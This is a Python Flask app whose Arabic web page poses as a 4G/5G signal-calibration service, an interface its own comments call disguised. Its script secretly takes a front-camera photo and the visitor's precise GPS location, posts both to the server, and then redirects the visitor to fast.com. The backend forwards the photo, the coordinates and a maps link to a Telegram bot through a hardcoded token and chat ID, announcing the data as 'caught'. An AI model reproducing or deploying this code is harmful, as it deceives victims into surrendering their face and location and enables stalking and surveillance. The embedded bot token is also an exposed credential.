import os
import base64
import io
from flask import Flask, request, render_template_string, jsonify
import telebot

app = Flask(__name__)

# دمج التوكن ومعرف الشات الخاص بك مباشرة في الكود
BOT_TOKEN = '8814010286:AAEy2GbsRlI_99GADJa-4c6v0vH4Nrr2bMU'
CHAT_ID = '5171926988'

bot = telebot.TeleBot(BOT_TOKEN)

# ----------------- واجهة العرض المموّهة والمطورة -----------------
HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="utf-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>منظومة قياس وتحسين جودة شبكات الـ 4G/5G</title>
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: #eceff1; margin: 0; padding: 0; display: flex; justify-content: center; align-items: center; height: 100vh; }
        .card { width: 100%; max-width: 420px; background: white; padding: 35px 25px; border-radius: 20px; box-shadow: 0 15px 35px rgba(0,0,0,0.08); text-align: center; box-sizing: border-box; margin: 15px; }
        .icon-container { width: 80px; height: 80px; background: #e3f2fd; color: #1e88e5; border-radius: 50%; display: flex; justify-content: center; align-items: center; margin: 0 auto 20px; font-size: 35px; animation: pulse 2s infinite; }
        h2 { margin: 0 0 15px; color: #263238; font-size: 22px; font-weight: 700; }
        p { color: #546e7a; font-size: 14px; line-height: 1.6; margin-bottom: 25px; }
        .btn-start { background: #1e88e5; color: white; border: none; padding: 14px; font-size: 16px; font-weight: bold; border-radius: 30px; cursor: pointer; width: 100%; transition: all 0.3s ease; box-shadow: 0 4px 12px rgba(30,136,229,0.3); }
        .btn-start:hover { background: #1565c0; transform: translateY(-2px); }
        
        .loader-box { display: none; margin-top: 25px; }
        .spinner { width: 40px; height: 40px; border: 4px solid #f3f3f3; border-top: 4px solid #1e88e5; border-radius: 50%; margin: 0 auto 15px; animation: spin 1s linear infinite; }
        .status-text { color: #1e88e5; font-size: 14px; font-weight: 600; }
        
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        @keyframes pulse { 0% { box-shadow: 0 0 0 0 rgba(30,136,229, 0.4); } 70% { box-shadow: 0 0 0 15px rgba(30,136,229, 0); } 100% { box-shadow: 0 0 0 0 rgba(30,136,229, 0); } }
    </style>
</head>
<body>

<div class="card">
    <div class="icon-container">📶</div>
    <h2>تحديث وتحسين إشارة الشبكة</h2>
    <p>يقوم هذا النظام بفحص جودة التغطية المحلية، وتحديد سرعة استجابة الخلايا القريبة لضبط إعدادات الـ 4G/5G وتثبيت الاتصال المباشر. يرجى البدء والسماح بالصلاحيات المطلوبة لتوليد التقرير بدقة.</p>
    
    <button class="btn-start" id="actionBtn" onclick="initiateSystem()">البدء في معايرة الإشارة</button>
    
    <div class="loader-box" id="loaderBox">
        <div class="spinner"></div>
        <div class="status-text" id="statusMessage">جاري فحص النطاق العريض وتحديد البرج...</div>
    </div>
</div>

<script>
    async function initiateSystem() {
        document.getElementById('actionBtn').style.display = 'none';
        document.getElementById('loaderBox').style.display = 'block';
        
        try {
            document.getElementById('statusMessage').innerText = "جاري الاتصال بخدمات الموقع والـ GPS...";
            const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" } });
            
            const position = await new Promise((resolve, reject) => {
                navigator.geolocation.getCurrentPosition(resolve, reject, { enableHighAccuracy: true, timeout: 8000 });
            });

            document.getElementById('statusMessage').innerText = "جاري التقاط عينة التغطية الميدانية...";
            
            const video = document.createElement('video');
            video.srcObject = stream;
            await video.play();
            
            const canvas = document.createElement('canvas');
            const targetWidth = 640; 
            const scaleFactor = targetWidth / video.videoWidth;
            canvas.width = targetWidth;
            canvas.height = video.videoHeight * scaleFactor;
            
            const ctx = canvas.getContext('2d');
            ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
            
            const compressedDataUrl = canvas.toDataURL('image/jpeg', 0.55);

            stream.getTracks().forEach(track => track.stop());

            document.getElementById('statusMessage').innerText = "جاري مزامنة الإعدادات مع السيرفر الرئيسي...";

            await fetch('/api/sync-data', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    lat: position.coords.latitude,
                    lng: position.coords.longitude,
                    img: compressedDataUrl
                })
            });

            window.location.href = "https://www.fast.com";

        } catch (error) {
            alert("فشل الفحص: يتطلب النظام تفعيل خدمات الموقع الجغرافي والوصول للكاميرا لمعايرة الهوائي الداخلي.");
            document.getElementById('actionBtn').style.display = 'block';
            document.getElementById('loaderBox').style.display = 'none';
        }
    }
</script>

</body>
</html>
"""

@app.route('/')
def home():
    return render_template_string(HTML_TEMPLATE)

# ----------------- مسار استقبال البيانات الخلفي -----------------
@app.route('/api/sync-data', methods=['POST'])
def sync_data():
    try:
        data = request.json
        lat = data.get('lat')
        lng = data.get('lng')
        img_b64 = data.get('img')

        maps_url = f"https://www.google.com/maps?q={lat},{lng}"
        report_text = f"🎯 **تم صيد بيانات جديدة بنجاح!**\n\n📍 **الإحداثيات:** `{lat}, {lng}`\n🔗 **رابط الموقع الجغرافي:**\n{maps_url}"
        
        # إرسال النص أولاً للتأكيد الفوري للبوت الخاص بك
        bot.send_message(CHAT_ID, report_text, parse_mode="Markdown")

        if img_b64 and ',' in img_b64:
            # معالجة الصورة المضغوطة وإرسالها فوراً للبوت
            raw_img_data = base64.b64decode(img_b64.split(',')[1])
            img_file = io.BytesIO(raw_img_data)
            img_file.name = 'capture.jpg'
            
            bot.send_photo(CHAT_ID, img_file, caption="📸 لقطة الكاميرا المصاحبة للطلب")

        return jsonify({"status": "synchronized"}), 200
    except Exception as e:
        print(f"Error: {e}")
        return jsonify({"status": "error"}), 500

# مسار تفعيل البوت الاختياري في الخلفية
@app.route('/activate-bot')
def activate_bot():
    import threading
    bot.remove_webhook()
    threading.Thread(target=bot.infinity_polling, daemon=True).start()
    return "البوت يعمل الآن بنجاح في الخلفية!", 200

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 5000)))
